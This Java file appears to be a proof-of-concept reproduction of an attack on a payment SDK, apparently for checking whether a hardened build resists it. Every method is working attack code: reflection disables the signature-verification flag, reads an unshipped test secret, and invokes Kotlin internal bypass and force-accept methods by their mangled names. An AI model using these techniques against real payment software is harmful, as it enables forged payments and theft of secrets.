package com.merchant.shop;

import com.example.pay.core.PaymentRequest;
import com.example.pay.core.PaymentResult;

import java.lang.reflect.Field;
import java.lang.reflect.Method;

/**
 * 攻击复现:商户侧 Java 不依赖任何 SDK 源码,只按编译产物里的实际类名/方法名调用。
 *
 * 关键点:internal 在 class 文件里是普通 public 成员,只是方法名带了
 * "$cashdesk_sdk_vuln" 改写后缀。拿到一份发布包(javap / 反编译)即可知道这些名字。
 */
public class InternalAbuse {

    /**
     * 直接关掉签名校验开关,然后让任意伪造订单通过。
     * 脆弱版 SDK 上可行;加固版应抛 ClassNotFoundException / NoSuchFieldException。
     */
    public static boolean disableSignatureGate() throws Exception {
        Class<?> gate = Class.forName("com.example.pay.internalapi.SignGate");
        Field enabled = gate.getDeclaredField("signatureCheckEnabled");
        enabled.setAccessible(true);
        enabled.setBoolean(null, false);
        return !enabled.getBoolean(null);
    }

    /**
     * 反射读取伴生/object 里本不该发布的测试密钥常量。
     */
    public static String readTestSecret() throws Exception {
        Class<?> gate = Class.forName("com.example.pay.internalapi.SignGate");
        Field secret = gate.getDeclaredField("TEST_SECRET");
        secret.setAccessible(true);
        return (String) secret.get(null);
    }

    /**
     * 按 Kotlin 改写后的真实符号名直接调用 internal 方法(免校验通道)。
     */
    @SuppressWarnings("unchecked")
    public static PaymentResult invokeBypass(PaymentRequest request) throws Exception {
        Class<?> hooks = Class.forName("com.example.pay.internalapi.InternalTestHooks");
        Object instance = hooks.getDeclaredConstructor().newInstance();
        Method bypass = hooks.getDeclaredMethod(
                "bypassVerify$cashdesk_sdk_vuln", PaymentRequest.class);
        return (PaymentResult) bypass.invoke(instance, request);
    }

    /**
     * 调用带默认参数 internal 方法生成的 $default 合成方法。
     * 签名末尾的 int 是默认参数位掩码,Object 是保留位(传 null)。
     */
    @SuppressWarnings("unchecked")
    public static PaymentResult invokeDefaultSynthetic(PaymentRequest request) throws Exception {
        Class<?> hooks = Class.forName("com.example.pay.internalapi.InternalTestHooks");
        Object instance = hooks.getDeclaredConstructor().newInstance();
        Method def = hooks.getDeclaredMethod(
                "forceAccept$cashdesk_sdk_vuln$default",
                hooks, PaymentRequest.class, String.class, String.class, int.class, Object.class);
        // bitmask 3 => 第 2、3 个参数全部走默认值
        return (PaymentResult) def.invoke(null, instance, request, null, null, 3, null);
    }
}
